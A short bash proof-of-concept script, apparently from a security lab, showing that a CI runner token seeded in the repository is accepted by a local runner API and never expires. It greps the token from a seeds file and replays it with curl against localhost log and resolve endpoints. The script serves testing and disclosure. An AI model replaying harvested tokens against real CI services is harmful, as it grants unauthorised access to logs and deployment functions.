#!/usr/bin/env bash
# PoC A07: Authentication failures - static shared runner token.
# Shows that the CI token is (a) seeded in the repository, (b) accepted as a
# valid runner credential and (c) never expires, so any leak is permanent.
set -euo pipefail
cd "$(dirname "$0")/.."

TOKEN=$(grep '^RUNNER_SERVICE_TOKEN' lab/runner/seeds.env | cut -d= -f2 | tr -d '" ')
echo "== PoC A07: presenting the repository-seeded CI token as a runner =="
curl -sS -H "X-Runner-Token: $TOKEN" http://127.0.0.1:8080/api/runner/logs?path=app.log
echo
echo "== PoC A07: token reuse for /api/runner/resolve (should be 200) =="
curl -sS -o /dev/null -w 'HTTP %{http_code}\n' \
    -H "X-Runner-Token: $TOKEN" \
    http://127.0.0.1:8080/api/runner/resolve/deploy-runner-utils
